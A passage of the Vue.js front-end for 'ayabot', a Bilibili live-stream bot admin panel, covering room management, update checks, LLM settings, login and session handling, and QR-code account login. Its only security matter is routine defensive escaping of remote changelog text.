            statsBusy.value = true;
            try {
                const res = await fetch(`/api/rooms/${rid}/stats_repair`, {
                    method: 'POST', credentials: 'include',
                });
                const data = await res.json();
                if (!res.ok || !data.ok) throw new Error(data.error || res.status);
                const after = data.after || {};
                statsRows.value = (after.gift_mismatch || []).slice(0, 20);
                statsDirty.value = !after.ok;
                statsOk.value = !!after.ok;
                statsMsg.value = after.ok
                    ? `✅ 已重算 ${data.rebuilt_months} 个月份，明细与汇总现在一致`
                    : `⚠️ 重算后仍有 ${after.gift_mismatch_count} 处偏差（可能是明细里就缺数据）`;
            } catch (e) {
                statsMsg.value = '重算失败: ' + e.message;
                statsOk.value = false;
            } finally { statsBusy.value = false; }
        }

        // Room API config
        const roomApiEnabled = ref(false);
        const roomApiUrl = ref('');
        const roomApiFullKey = ref('');
        const roomApiBusy = ref(false);
        const apiMsg = ref('');
        const apiMsgOk = ref(false);

        // Danmaku Log
        const danmakuRows = ref([]);
        const danmakuErr = ref('');
        const danmakuOffset = ref(0);
        const danmakuLimit = ref(50);
        const danmakuTotal = ref(0);
        const danmakuPage = Vue.computed(() => Math.floor(danmakuOffset.value / danmakuLimit.value) + 1);
        // Danmaku date calendar
        const dmDates = ref([]);
        const dmDatesSet = ref(new Set());
        const dmCalYear = ref(new Date().getFullYear());
        const dmCalMonth = ref(new Date().getMonth());
        const dmSelectedDates = ref(new Set());
        const dmShowCal = ref(false);
        const dmDateFrom = ref('');
        const dmDateTo = ref('');
        const dmAsc = ref(false);
        const dmCalDays = Vue.computed(() => {
            const y = dmCalYear.value, m = dmCalMonth.value;
            const fd = new Date(y, m, 1).getDay();
            const dim = new Date(y, m + 1, 0).getDate();
            const cells = [];
            for (let i = 0; i < fd; i++) cells.push(null);
            for (let d = 1; d <= dim; d++) {
                const ymd = `${y}-${String(m+1).padStart(2,'0')}-${String(d).padStart(2,'0')}`;
                cells.push({ d, ymd, hasData: dmDatesSet.value.has(ymd), selected: dmSelectedDates.value.has(ymd) });
            }
            return cells;
        });

        // Room Management
        const rooms = ref([]);
        const showCreateRoom = ref(false);
        const newRoomUid = ref(0);
        const newRoomName = ref('');
        const newRoomAnchorName = ref('');  // 自动获取的主播用户名
        const newRoomPort = ref(8001);
        const newRoomDisplayId = ref(0);
        const creatingRoom = ref(false);
        const createRoomMsg = ref('');
        const createRoomOk = ref(false);
        const editingRoom = ref(null);
        const roomConfig = ref(null);
        const roomSaveMsg = ref('');
        const roomSaveOk = ref(false);
        const editingRoomName = ref(false);
        const roomNameEdit = ref('');

        // ── 检查更新 ──
        const showUpdateModal = ref(false);
        const updateChecking = ref(false);
        const updateError = ref('');
        const updateData = ref(null);
        // 启动时静默检查到的更新（管理员才提示；可忽略某个版本）
        const silentUpdate = ref(null);
        const updateNotice = ref('');   // 非空 = 有未忽略的新版本，值是版本号
        const showChangelog = ref(false);
        const changelogContent = ref('');
        async function viewChangelog() {
            showChangelog.value = true;
            if (!changelogContent.value) {
                // 要看的版本：优先弹窗里查到的最新版，否则当前版本
                const target = ((updateData.value && updateData.value.latest) ||
                                (silentUpdate.value && silentUpdate.value.latest) || '').replace(/^v/i, '');
                const curEl = document.querySelector('[data-ayabot-version]');
                const current = (curEl ? curEl.getAttribute('data-ayabot-version') : '0').replace(/^v/i, '');
                const ver = target || current;
                changelogContent.value = '*正在加载…*';
                try {
                    // 服务端经国内镜像代取（浏览器直连 api.github.com 在国内常失败）
                    const r = await fetch(`/api/update/changelog?version=${encodeURIComponent(ver)}`, {
                        credentials: 'include',
                        signal: AbortSignal.timeout(15000),
                    });
                    const j = await r.json();
                    if (j.ok && j.body) {
                        changelogContent.value = j.body;
                    } else {
                        changelogContent.value = '*无法加载更新日志*';
                    }
                } catch(e) {
                    changelogContent.value = '*加载失败: ' + e.message + '*';
                }
            }
        }
        function escapeHtml(s) {
            return String(s)
                .replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;')
                .replace(/"/g, '&quot;').replace(/'/g, '&#39;');
        }
        function renderMarkdown(text) {
            if (!text) return '';
            // 先整体转义：更新日志来自远端（GitHub Release），
            // 之前是直接把原文塞进 v-html —— 正文里一个 <img onerror> 就能执行。
            return escapeHtml(text)
                // 标题
                .replace(/^#### (.*$)/gm, '<h4 class="font-bold text-sm mt-3 mb-1">$1</h4>')
                .replace(/^### (.*$)/gm, '<h3 class="font-bold text-base mt-3 mb-1">$1</h3>')
                .replace(/^## (.*$)/gm, '<h2 class="font-bold text-lg mt-4 mb-1">$1</h2>')
                .replace(/^# (.*$)/gm, '<h1 class="font-bold text-xl mt-4 mb-1">$1</h1>')
                // 粗体
                .replace(/\*\*(.*?)\*\*/g, '<strong>$1</strong>')
                // 行内代码
                .replace(/`([^`]+)`/g, '<code class="bg-gray-100 px-1 rounded text-xs font-mono">$1</code>')
                // 无序列表
                .replace(/^- (.*$)/gm, '<li class="ml-4 list-disc">$1</li>')
                // 链接
                .replace(/\[([^\]]+)\]\(([^)]+)\)/g, function (m, label, href) {
                    // 只放行 http(s)/mailto，杜绝 javascript: / data: 伪协议
                    if (!/^(https?:|mailto:)/i.test(href)) return label;
                    return '<a href="' + href + '" target="_blank" rel="noopener noreferrer" '
                         + 'class="text-blue-500 hover:underline">' + label + '</a>';
                })
                // 换行
                .replace(/\n\n/g, '</p><p class="my-2">')
                .replace(/\n/g, '<br>');
        }
        function toUpdateData(j) {
            return {
                hasUpdate: !!j.has_update,
                current: j.current,
                latest: j.latest,
                url: j.page_url || 'https://github.com/yujianke100/ayabot/releases',
                changelogUrl: j.page_url || 'https://github.com/yujianke100/ayabot/releases',
                downloads: j.downloads || [],
                recommended: j.recommended || null,
                metaSource: j.meta_source || '',
                changelog: j.changelog || '',
                elapsedMs: j.elapsed_ms || 0,
                cached: !!j.cached,
                cacheAge: j.cache_age || 0,
            };
        }
        async function checkUpdate() {
            showUpdateModal.value = true;
            updateChecking.value = true;
            updateError.value = '';
            updateData.value = null;
            try {
                // 先取服务端缓存（通常秒回），有就先显示
                const r = await fetch('/api/update/check', {
                    credentials: 'include',
                    signal: AbortSignal.timeout(20000)
                });
                if (!r.ok) throw new Error(`HTTP ${r.status}`);
                const j = await r.json();
                if (!j.ok) throw new Error(j.error || '无法获取版本信息');
                updateData.value = toUpdateData(j);
                updateChecking.value = false;
                // 手动检查过就同步提示状态（有更新 → 亮红点；已验证最新 → 清掉）
                if (j.has_update) {
                    updateNotice.value = j.latest;
                } else {
                    updateNotice.value = '';
                }
                // 缓存超过 2 分钟，再向国内镜像实测一次（界面已经先显示了，慢了也无感）
                if (j.cached && (j.cache_age || 0) > 120) {
                    fetch('/api/update/check?force=1', {
                        credentials: 'include',
                        signal: AbortSignal.timeout(20000)
                    }).then(r2 => (r2.ok ? r2.json() : null)).then(j2 => {
                        if (j2 && j2.ok) {
                            updateData.value = toUpdateData(j2);
                            updateNotice.value = j2.has_update ? j2.latest : '';
                        }
                    }).catch(() => {});
                }
            } catch(e) {
                updateChecking.value = false;
                // 兜底：老版本/离线环境仍直接问 GitHub
                try {
                    const r2 = await fetch('https://api.github.com/repos/yujianke100/ayabot/releases/latest', {
                        signal: AbortSignal.timeout(8000)
                    });
                    if (!r2.ok) throw new Error(`HTTP ${r2.status}`);
                    const j2 = await r2.json();
                    const latest = (j2.tag_name || '').replace(/^v/i, '');
                    const verEl = document.querySelector('[data-ayabot-version]');
                    const current = (verEl ? verEl.getAttribute('data-ayabot-version') : '0').replace(/^v/i, '');
                    const asset = `https://github.com/yujianke100/ayabot/releases/download/v${latest}/Ayabot-latest.exe`;
                    updateData.value = {
                        hasUpdate: latest.localeCompare(current, undefined, {numeric: true}) > 0,
                        current: 'v' + current,
                        latest: 'v' + latest,
                        url: j2.html_url || 'https://github.com/yujianke100/ayabot/releases',
                        changelogUrl: 'https://github.com/yujianke100/ayabot/releases/tag/v' + latest,
                        downloads: [{name: 'GitHub', url: asset, ok: true}],
                        recommended: {name: 'GitHub', url: asset, ok: true},
                        metaSource: 'GitHub（前端直连）',
                        changelog: j2.body || '',
                    };
                } catch(e2) {
                    updateError.value = (e.message || '') + ' / ' + (e2.message || '网络错误');
                }
            } finally {
                updateChecking.value = false;
            }
        }

        // ── 启动静默检查更新（不打断操作，只在导航栏亮一个提示） ──
        function _ignoredVersion() {
            try { return localStorage.getItem('ayabot_ignored_version') || ''; } catch(e) { return ''; }
        }
        async function silentCheckUpdate() {
            if (userRole.value !== 'admin') return;   // 只有管理员能更新，普通用户不打扰
            try {
                // 不带 force：服务端 10 分钟内的结果直接复用，打开/刷新页面几乎立刻有结果
                const r = await fetch('/api/update/check', {
                    credentials: 'include',
                    signal: AbortSignal.timeout(20000),
                });
                if (!r.ok) return;
                const j = await r.json();
                if (!j.ok || !j.has_update) return;
                if (j.latest && j.latest === _ignoredVersion()) return;
                silentUpdate.value = toUpdateData(j);
                updateNotice.value = j.latest;
            } catch(e) {
                // 网络不通就静默失败，绝不弹错误打断用户
            }
        }
        function openUpdateNotice() {
            if (silentUpdate.value) {
                // 用启动时已探测好的结果，点开即显示（不再等一遍测速）
                updateError.value = '';
                updateData.value = silentUpdate.value;
                showUpdateModal.value = true;
                return;
            }
            checkUpdate();
        }
        function ignoreUpdate() {
            const ver = (updateData.value && updateData.value.latest) || updateNotice.value || '';
            try { localStorage.setItem('ayabot_ignored_version', ver); } catch(e) { /* 无痕模式忽略 */ }
            silentUpdate.value = null;
            updateNotice.value = '';
            showUpdateModal.value = false;
        }

        // 模板管理
        const llmTemplates = ref([]);
        const botTemplates = ref([]);
        const showAddTemplate = ref(null);  // 'llm' | 'bot' | null
        const templateFormName = ref('');
        const templateFormImportRoom = ref('');
        const savingTemplate = ref(false);
        const templateFormMsg = ref('');
        const templateFormOk = ref(false);
        const newRoomLlmTemplate = ref('');
        const newRoomBotTemplate = ref('');
        // 输入 UID 时自动查询主播用户名（通过后端代理，避免跨域）
        watch(newRoomUid, async (val) => {
            if (!val || val < 1000) { newRoomAnchorName.value = ''; return; }
            newRoomAnchorName.value = '查询中...';
            try {
                const r = await fetch(`/api/bilibili/user_info?mid=${val}`, {credentials: 'include'});
                if (!r.ok) { newRoomAnchorName.value = '(查询失败)'; return; }
                const j = await r.json();
                newRoomAnchorName.value = (j.code === 0 && j.name) ? j.name : '(未找到)';
            } catch(e) { newRoomAnchorName.value = '(查询失败)'; }
        });
        const restartingAll = ref(false);
        const startingRooms = ref(new Set());
        const restartAllMsg = ref('');
        const restartAllOk = ref(false);
        const applyLlmTemplate = ref('');
        const applyBotTemplate = ref('');
        const applyTemplateMsg = ref('');
        const applyTemplateOk = ref(false);

        // 配置区折叠状态（默认全部收起，accordion 模式：开一个关其他）
        const configSections = ref({
            rateLimit: false,
            features: true,
            filter: false,
            templates: false,
            periodic: false,
            uidWelcome: false,
        });
        function toggleSection(key) {
            const next = !configSections.value[key];
            // 收起所有
            for (const k in configSections.value) configSections.value[k] = false;
            // 只打开点击的那个
            configSections.value[key] = next;
        }

        // LLM Config
        const llmEnabled = ref(false);
        const llmProvider = ref('openai');
        const llmApiKey = ref('');
        const llmApiKeyReal = ref('');  // 真实的 API key（不掩码）
        const showMsTip = ref(false);   // 魔搭免费额度提示：详细说明是否展开
        const msPicked = ref(false);    // 点过「一键填入魔搭配置」
        const MS_BASE_URL = 'https://api-inference.modelscope.cn/v1';
        const MS_MODEL = 'Qwen/Qwen2.5-7B-Instruct';
        const llmBaseUrl = ref('');
        const llmModel = ref('');
        // 一键把接口格式 / Base URL 填成魔搭的（用户只需要粘贴自己领的 Key）
        // 模型名只在没填的时候才补默认值，避免覆盖用户已经配好能用的模型
        function applyModelScope() {
            llmProvider.value = 'openai';       // 魔搭走 OpenAI 兼容接口
            llmBaseUrl.value = MS_BASE_URL;
            if (!llmModel.value) {
                llmModel.value = MS_MODEL;
            }
            msPicked.value = true;
        }
        const llmWakeWord = ref('ayabot');
        const llmTemp = ref(0.7);
        const llmTopP = ref(0.9);
        const llmMaxTokens = ref(150);
        const llmPrompt = ref('');
        const llmSaveMsg = ref('');
        const llmSaveOk = ref(false);
        const llmTestText = ref('');
        const llmTestResp = ref('');

        // LLM Context Config
        const ctxEnabled = ref(true);
        const ctxMode = ref('isolated');
        const ctxContent = ref('llm_only');
        const ctxMaxMsg = ref(10);

        // General Config
        const cfgHost = ref('0.0.0.0');
        const cfgPort = ref(19810);
        const cfgRoomId = ref(0);
        const cfgAnchorUid = ref(0);
        const cfgWelcomeCd = ref(600);
        const cfgThanksCd = ref(10);
        const cfgSendInterval = ref(1.2);
        const cfgRetry = ref(2);
        const cfgMaxQueue = ref(50);
        const cfgReplyDelay = ref(1.0);
        const cfgWelcomeOn = ref(true);
        const cfgThanksOn = ref(true);
        const cfgBlindboxOn = ref(true);
        const cfgGuardOn = ref(true);
        const cfgConnectedMsg = ref(false);
        const cfgWelcomeTmpl = ref('');
        const cfgThanksTmpl = ref('');
        const cfgGuardCaptain = ref('');
        const cfgGuardCommander = ref('');
        const cfgGuardGovernor = ref('');
        const cfgGuardDefault = ref('');
        const cfgConnMsg = ref('');
        const cfgPeriodicOn = ref(true);
        const cfgPeriodicInterval = ref(600);
        const cfgPeriodicTmpl = ref('');
        const cfgSaveMsg = ref('');
        const cfgSaveOk = ref(false);
        const restartMsg = ref('');
        const restartOk = ref(false);

        // B站 登录
        let biliPollTimer = null;
        const biliLoginState = ref('idle');
        const biliQrImage = ref('');
        const biliLoginError = ref('');
        const biliSessionId = ref('');

        let chartInst = null;

        // ── Auth ──
        async function doLogin() {
            loginErr.value = '';
            try {
                const res = await fetch('/api/login', {
                    method: 'POST',
                    headers: {'Content-Type':'application/json'},
                    body: JSON.stringify({username: loginUser.value, password: loginPass.value})
                });
                if (!res.ok) {
                    // 429 是限速，不是密码错；混在一起会让用户一直重试
                    let msg = '账号或密码错误';
                    if (res.status === 429) {
                        try { msg = (await res.json()).error || '尝试过于频繁，请稍后再试'; }
                        catch(e) { msg = '尝试过于频繁，请稍后再试'; }
                    }
                    loginErr.value = msg;
                    return;
                }
                const data = await res.json();
                loggedIn.value = true;
                sessionExpired.value = false;   // 重新登录成功，摘掉过期横幅
                userRole.value = data.role || '';
                // 校准「今天」：日期默认值要用后端配置时区算出来的那天
                syncServerTime();
                if (!loginUser.value && data.username) loginUser.value = data.username;
                if (data.must_reset_password) {
                    mustResetPwd.value = true;
                    showChangePwd.value = true;
                    changePwdNewUser.value = loginUser.value;
                    changePwdOld.value = loginPass.value; // 默认密码即登录密码
                    changePwdNew.value = '';
                    changePwdConfirm.value = '';
                    changePwdMsg.value = '⚠️ 首次登录请先修改默认密码';
                    changePwdOk.value = false;
                    return;
                }
                await afterLogin();
            } catch(e) { loginErr.value = '登录失败: ' + e.message; }
        }

        // 登录成功后要做的加载（登录与会话恢复共用）
        async function afterLogin() {
            await loadLlmConfig();
            await loadGeneralConfig();
            await loadRooms();
            await loadAccounts();
            await loadUsers();
            await loadTemplates();
            // 房间状态/凭证失效需要实时反映（守护进程会自动重启/等待登录）
            if (!window.__roomStatusTimer) {
                window.__roomStatusTimer = setInterval(() => {
                    if (loggedIn.value) loadRooms();
                }, 15000);
            }
            // 进去后静默查一次更新：有新版本就在导航栏亮提示，不弹窗打断
            if (!window.__updateTimer) {
                window.__updateTimer = setTimeout(() => { silentCheckUpdate(); }, 4000);
            }
        }

        // 刷新页面后恢复登录态。
        // 不能用 document.cookie 判断：session cookie 是 **httponly** 的，
        // JS 读不到它 —— 以前就是这么猜的，于是每按一次 F5 都要重新登录
        // （服务端会话明明还有效）。这里直接问服务端。
        const bootChecked = ref(false);
        async function restoreSession() {
            try {
                const res = await fetch('/api/me', {credentials: 'include'});
                if (!res.ok) return;                    // 没会话 → 留在登录框
                const data = await res.json();
                if (!data || !data.ok) return;
                loggedIn.value = true;
                userRole.value = data.role || '';
                if (data.username) loginUser.value = data.username;
                if (data.must_reset_password) {
                    mustResetPwd.value = true;
                    showChangePwd.value = true;
                    changePwdNewUser.value = data.username || '';
                    changePwdMsg.value = '⚠️ 首次登录请先修改默认密码';
                    changePwdOk.value = false;
                    return;
                }
                syncServerTime();
                await afterLogin();
            } catch(e) { /* 网络问题就退回登录框 */ }
            finally { bootChecked.value = true; }
        }
        async function doLogout() {
            // 必须让服务端把 token 删掉：cookie 是 httponly 的，
            // 前端改 document.cookie 根本改不动它（以前「退出登录」形同虚设）
            try { await fetch('/api/logout', {method: 'POST', credentials: 'include'}); }
            catch(e) { /* 就算请求失败也要把界面收起来 */ }
            loggedIn.value = false;
            tab.value = 'rooms';
            userRole.value = '';
            showUserMenu.value = false;
            loginPass.value = '';
            bootChecked.value = true;
            // 必须清干净：不清的话换个账号登录时，头部还显示上一个用户名
            // （doLogin 里是 `if (!loginUser.value && data.username) …`，
            //  旧值留着就不会被覆盖），房间列表也还是上一个人的
            loginUser.value = '';
            rooms.value = [];
            allRooms.value = [];
            selectedRoom.value = null;
        }

        // ── Helpers ──
        function proxyImg(url) {
            if (!url) return '';
            if (url.startsWith('data:') || url.startsWith('blob:')) return url;
            if (url.startsWith('/api/')) return url;
            return '/api/proxy_image?url=' + encodeURIComponent(url);
        }
        function fmtTime(ts) {
            if (!ts) return '';
            const d = new Date(ts * 1000);
            return d.toLocaleTimeString('zh-CN', {hour:'2-digit',minute:'2-digit'});
        }
        function cardBgClass(guardLevel) {
            if (guardLevel === 3) return 'bg-captain';
            if (guardLevel === 2) return 'bg-commander';
            if (guardLevel === 1) return 'bg-governor';
            return 'bg-default';
        }
        function guardLabel(guardLevel) {
            if (guardLevel === 3) return '舰长';
            if (guardLevel === 2) return '提督';
            if (guardLevel === 1) return '总督';
            return '';
        }
        function guardBadgeClass(guardLevel) {
            if (guardLevel === 3) return 'bg-blue-500';
            if (guardLevel === 2) return 'bg-purple-600';
            if (guardLevel === 1) return 'bg-amber-500';
            return '';
        }

        // ── Room Detail ──
        // 房间级请求的「迟到的响应」：切到房间 B 之后，房间 A 的请求才回来，
        // 回来就把 A 的数据写进了 B 的页面。上舰记录是进房间就自动查的，
        // 大库查一次可能要一两秒，手快切个房间就会看到「B 房间的上舰名单是 A 的」。
        // 排行/弹幕/日志长得一模一样，很容易据此得出错误结论。
        function _roomStillCurrent(roomId) {
            return String(selectedRoom.value?.room_id || '') === String(roomId || '');
        }
        function selectRoom(r) {
            selectedRoom.value = r;
            roomSubTab.value = 'ranking';
            selectedRoomAccount.value = r.account_uid || '';
            // 清除上一个房间的查询状态
            _clearRoomState();
            // 加载房间 API 配置
            loadRoomApiConfig();
            // 上舰记录自动加载（排行仍需点「查询」）
            loadGuards();
        }
        function goBackRoomList() {
            selectedRoom.value = null;
            roomSubTab.value = 'ranking';
            _clearRoomState();
        }
        function _clearRoomState() {
            ranking.value = [];
            errRanking.value = '';
            guardItems.value = [];
            guardTotals.value = null;
            exportList.value = [];
            exportDates.value = [];
            exportDatesSet.value = new Set();
            errExport.value = '';
            eModeAll.value = false;
            eUid.value = 0;
            eName.value = '';
            eDate.value = serverToday.value;
            eSelectedDates.value = [serverToday.value];
            eAllUserDates.value = [];
            eType.value = 'all';
            eSort.value = 'uname';
            eMergeGifts.value = false;
            ePerCol.value = 6;
            eColWidth.value = 340;
            exporting.value = false;
            showCalendar.value = false;
            roomConfig.value = null;
            // 日志内容也必须清：不清就会在房间 B 的「日志」标签里继续显示房间 A 的
            // bot.log（这两行长得一模一样，很容易看错房间排查问题）
            botLogContent.value = '';
        }
        function startEditRoomName() {
            roomNameEdit.value = selectedRoom.value?.room_name || '';
            editingRoomName.value = true;
        }
        async function saveRoomName() {
            const name = roomNameEdit.value?.trim() || '';
            const rid = selectedRoom.value?.room_id;
            if (!rid) return;
            try {
                const res = await fetch(`/api/rooms/${rid}/config`, {
                    method: 'POST', headers: {'Content-Type':'application/json'}, credentials: 'include',
                    body: JSON.stringify({room_name: name}),
                });
                if (res.status === 401) { loggedIn.value = false; return; }
                let detail = '';
                let data = {};
                try { data = await res.json(); } catch (e) { /* 非 JSON */ }
                if (data && data.error) detail = data.error;
                if (!res.ok || !data.ok) throw new Error(detail || `HTTP ${res.status}`);
                // 只有真的存上了才关编辑框：以前是先关框再请求，失败时
                // 框已经收起、名字没变，用户完全不知道发生了什么。
                editingRoomName.value = false;
                selectedRoom.value.room_name = name;
                await loadRooms();
            } catch(e) {
                roomSaveMsg.value = '❌ 改名失败：' + (e.message || e);
                roomSaveOk.value = false;
                setTimeout(() => { roomSaveMsg.value = ''; }, 5000);
            }
        }
        function exportRoomConfig() {
            const rid = selectedRoom.value?.room_id;
            if (!rid) return;
            downloadJson('/api/rooms/'+rid+'/config/export', 'room_'+rid+'_config.json');
        }
        function importRoomConfig() {
            const rid = selectedRoom.value?.room_id;
            if (!rid) return;
            importJsonFile('选择机器人配置 JSON','/api/rooms/'+rid+'/config/import',()=>editRoomConfig(rid));
        }
        async function afterImportLlm() {
            // 导入全局 LLM 配置后，如果在房间内还需同步写入房间配置
            if (selectedRoom.value?.room_id) {
                try {
                    const r = await fetch('/api/llm_config/export', {credentials:'include'});
                    const d = await r.json();
                    await fetch('/api/rooms/'+selectedRoom.value.room_id+'/config', {
                        method:'POST', headers:{'Content-Type':'application/json'},
                        credentials:'include', body:JSON.stringify({llm:d}),
                    });
                } catch(e) { /* best-effort */ }
            }
            editRoomConfig(selectedRoom?.value?.room_id);
            setTimeout(loadLlmConfig, 300);
        }
        function selectRoomSubTab(key) {
            roomSubTab.value = key;
            if (key === 'manage' && selectedRoom.value) {
                loadXmlImports();
            }
            if ((key === 'config' || key === 'llm') && selectedRoom.value) {
                editRoomConfig(selectedRoom.value.room_id);
            }
            if (key === 'llm') {
                // AI 页面启动后等待 roomConfig 加载完毕再刷新 LLM 表单
                setTimeout(() => loadLlmConfig(), 100);
            }
            if (key === 'danmaku') {
                danmakuOffset.value = 0;
                dmSelectedDates.value = new Set();
                loadDmDates();
                loadDanmakuLog();
            }
            if (key === 'export') {
                loadUserDates();
            }
            if (key === 'ranking') {
                loadGuards();
            }
            if (key === 'log') {
                // 和「弹幕记录」一致：切进来就加载。以前只有「刷新」按钮会调
                // loadBotLog，进标签看到的是「暂无日志或日志文件不存在」——
                // 文件明明在，用户会以为日志功能坏了。
                loadBotLog();
            }
        }
        function toggleCreateRoom() { showCreateRoom.value = !showCreateRoom.value; }
        function toggleNewAccount() { showNewAccount.value = !showNewAccount.value; }
        // 登录失效时的一键恢复：跳到「用户管理 → B站账号」并直接开二维码
        async function goRelogin() {
            tab.value = 'users';
            showNewAccount.value = true;
            accountQrState.value = 'idle';
            accountQrError.value = '';
            window.scrollTo({ top: 0, behavior: 'smooth' });
            await startAccountLogin();
        }
        async function assignAccountToRoom() {
            const rid = selectedRoom.value?.room_id;
            if (!rid) return;
            accountAssignMsg.value = '';
            try {
                const res = await fetch(`/api/rooms/${rid}/config`, {
                    method: 'POST',
                    headers: {'Content-Type':'application/json'},
                    credentials: 'include',
                    body: JSON.stringify({account_uid: selectedRoomAccount.value || ''}),
                });
                const data = await res.json();
                if (data.ok) {
                    accountAssignMsg.value = '✅ 已保存';
                    accountAssignOk.value = true;
                    selectedRoom.value.account_uid = selectedRoomAccount.value;
                    await loadRooms();
                    await loadAccounts();
                } else {
                    accountAssignMsg.value = '❌ 保存失败';
                    accountAssignOk.value = false;
                }
            } catch(e) {
                accountAssignMsg.value = '❌ 保存失败';
                accountAssignOk.value = false;
            }
        }
        async function assignAccountAndRestart() {
            const rid = selectedRoom.value?.room_id;
            if (!rid) return;
            accountAssignMsg.value = '';
            accountRestarting.value = true;
            try {
                // 先保存账号
                const res = await fetch(`/api/rooms/${rid}/config`, {
                    method: 'POST',
                    headers: {'Content-Type':'application/json'},
                    credentials: 'include',
                    body: JSON.stringify({account_uid: selectedRoomAccount.value || ''}),
                });
                const data = await res.json();
                if (!data.ok) throw new Error(data.error || '保存失败');
                // 再重启 bot
                const restartRes = await fetch(`/api/rooms/${rid}/restart`, {
                    method: 'POST', credentials: 'include',
                });
                if (!restartRes.ok) {
                    // 后端会把原因放在 {"error": "启动失败：配置..."} 里，
                    // 只说「重启失败」等于把最有用的信息丢了
                    let why = '';
                    try { why = (await restartRes.json()).error || ''; } catch (e) { /* 非 JSON */ }
                    throw new Error(why || '重启失败');
                }
                accountAssignMsg.value = '✅ 已保存并重启';
                accountAssignOk.value = true;
                selectedRoom.value.account_uid = selectedRoomAccount.value;
                selectedRoom.value.status = 'running';
                await loadRooms();
                await loadAccounts();
            } catch(e) {
                accountAssignMsg.value = '❌ ' + e.message;
                accountAssignOk.value = false;
            } finally {
                accountRestarting.value = false;
            }
        }

        // ── Accounts Management ──
        async function loadAccounts() {
            try {
                const res = await fetch('/api/bili_accounts', {credentials: 'include'});
                if (res.status === 401) { loggedIn.value = false; return; }
                if (!res.ok) return;
                const data = await res.json();
                accounts.value = data.accounts || [];
            } catch(e) { /* ignore */ }
        }
        async function startAccountLogin() {
            accountLoggingIn.value = true;
            accountQrState.value = 'loading';
            accountQrError.value = '';
            if (accountsPollTimer) { clearInterval(accountsPollTimer); accountsPollTimer = null; }
            accountQrImage.value = '';
            try {
                const res = await fetch('/api/bili_accounts', {
                    method: 'POST',
                    headers: {'Content-Type':'application/json'},
                    credentials: 'include',
                    body: JSON.stringify({}),
                });
                if (!res.ok) throw new Error('请求失败');
                const data = await res.json();
                if (!data.ok) throw new Error(data.error || '生成二维码失败');
                accountQrImage.value = data.qr_image;
                accountSessionId.value = data.session_id;
                accountQrState.value = 'waiting';
                accountsPollTimer = setInterval(pollAccountLogin, 2000);
            } catch(e) {
                accountQrError.value = e.message;
                accountQrState.value = 'error';
            } finally {
                accountLoggingIn.value = false;
            }
        }
        function refreshQrCode() {
            // 停止旧轮询，重新生成二维码
            if (accountsPollTimer) { clearInterval(accountsPollTimer); accountsPollTimer = null; }
            accountSessionId.value = '';
            accountQrImage.value = '';
            accountQrState.value = 'idle';
            accountQrError.value = '';
            startAccountLogin();
        }
        async function pollAccountLogin() {
            if (!accountSessionId.value) return;
            try {
                const res = await fetch('/api/bili_accounts/status?session_id=' + accountSessionId.value, {
                    credentials: 'include',
                });
                if (!res.ok) return;
                const data = await res.json();
                if (data.state === 'done') {
                    accountQrState.value = 'done';
                    if (accountsPollTimer) { clearInterval(accountsPollTimer); accountsPollTimer = null; }
                    const saved = await saveAccountLogin();
                    if (!saved) {
                        // 保存失败：停留在错误状态，不关闭面板
                        return;
                    }
                    // 登录成功，自动关闭二维码面板
                    setTimeout(() => {
                        showNewAccount.value = false;
                        accountQrState.value = 'idle';
                        accountQrImage.value = '';
                        accountSessionId.value = '';
                    }, 1500);
                } else if (data.state === 'scanned') {
                    accountQrState.value = 'scanned';
                } else if (data.state === 'timeout') {
                    accountQrState.value = 'timeout';
                    if (accountsPollTimer) { clearInterval(accountsPollTimer); accountsPollTimer = null; }
                } else if (data.state === 'error') {
                    accountQrError.value = data.message || '登录失败';
                    accountQrState.value = 'error';
                    if (accountsPollTimer) { clearInterval(accountsPollTimer); accountsPollTimer = null; }
                }
                // 不处理 'waiting' - 保持当前状态
            } catch(e) { /* ignore */ }
        }
        async function saveAccountLogin() {
            let ok = false;
            try {
                const res = await fetch('/api/bili_accounts/save', {
                    method: 'POST',
                    headers: {'Content-Type':'application/json'},
                    credentials: 'include',
                    body: JSON.stringify({session_id: accountSessionId.value}),
                });
                const data = await res.json().catch(() => ({}));
                if (data.ok) {
                    ok = true;
                } else {
                    accountQrError.value = data.error || '保存凭据失败';
                }
            } catch(e) {
                accountQrError.value = '保存失败: ' + e.message;
            }
            if (!ok) {
                accountQrState.value = 'error';
            }
            await loadAccounts();
            // 扫码成功：机器人会自动拾取新凭证，刷新房间状态让提示消失
            await loadRooms();
            return ok;
        }
        async function refreshAccount(uid) {
            // 目前没有单独的刷新 API，重新加载列表
            await loadAccounts();
        }
        async function deleteAccount(uid, nickname) {
            if (!confirm(`⚠️ 确定删除 B站账号「${nickname || uid}」（${uid}）？`)) return;
            try {
                const res = await fetch(`/api/bili_accounts/${uid}`, {
                    method: 'DELETE', credentials: 'include',
                });
                if (!res.ok) throw new Error((await res.text()).slice(0,80));
                await loadAccounts();
            } catch(e) { alert('删除失败: ' + e.message); }
        }
        const editingNickname = ref(null);
        function startEditNickname(a) {
            a.editNick = a.nickname || '';
            editingNickname.value = a.uid;
        }
        async function saveNickname(a) {
            const nick = a.editNick?.trim();
            if (!nick) return;
            try {
                const res = await fetch(`/api/bili_accounts/${a.uid}/nickname`, {
                    method: 'POST',
                    headers: {'Content-Type':'application/json'},
                    credentials: 'include',
                    body: JSON.stringify({nickname: nick}),
                });
                if (!res.ok) throw new Error((await res.text()).slice(0,80));
                a.nickname = nick;
                editingNickname.value = null;
            } catch(e) { alert('修改失败: ' + e.message); }
        }
        // ── 验证队列（串行执行，避免并发卡顿） ──
        const verifyQueue = ref([]);
        const verifyingAll = ref(false);
        let _verifyProcessing = false;
        async function _processVerifyQueue() {
            if (_verifyProcessing || verifyQueue.value.length === 0) return;
            _verifyProcessing = true;
            while (verifyQueue.value.length > 0) {
                const uid = verifyQueue.value.shift();
                const acct = accounts.value.find(a => a.uid === uid);
                if (!acct) continue;
                acct.verifying = true;
                try {
                    const res = await fetch(`/api/bili_accounts/${uid}/verify`, {
                        method: 'POST', credentials: 'include',
                    });
                    const data = await res.json();
                    // 三态：true 有效 / false 失效 / null 没检查成（网络或 B站 接口不可用）。
                    // 以前 null 也会落到这里被当成 false，界面就把好账号标成「❌ 失效」，
                    // 用户于是去重扫二维码 —— 而 cookie 根本没坏。
                    acct.credential_ok = data.valid === true ? true
                        : (data.valid === false ? false : null);
                    acct.credential_unknown = data.valid === null || data.valid === undefined;
                    acct.credential_error = data.error || '';
                } catch(e) {
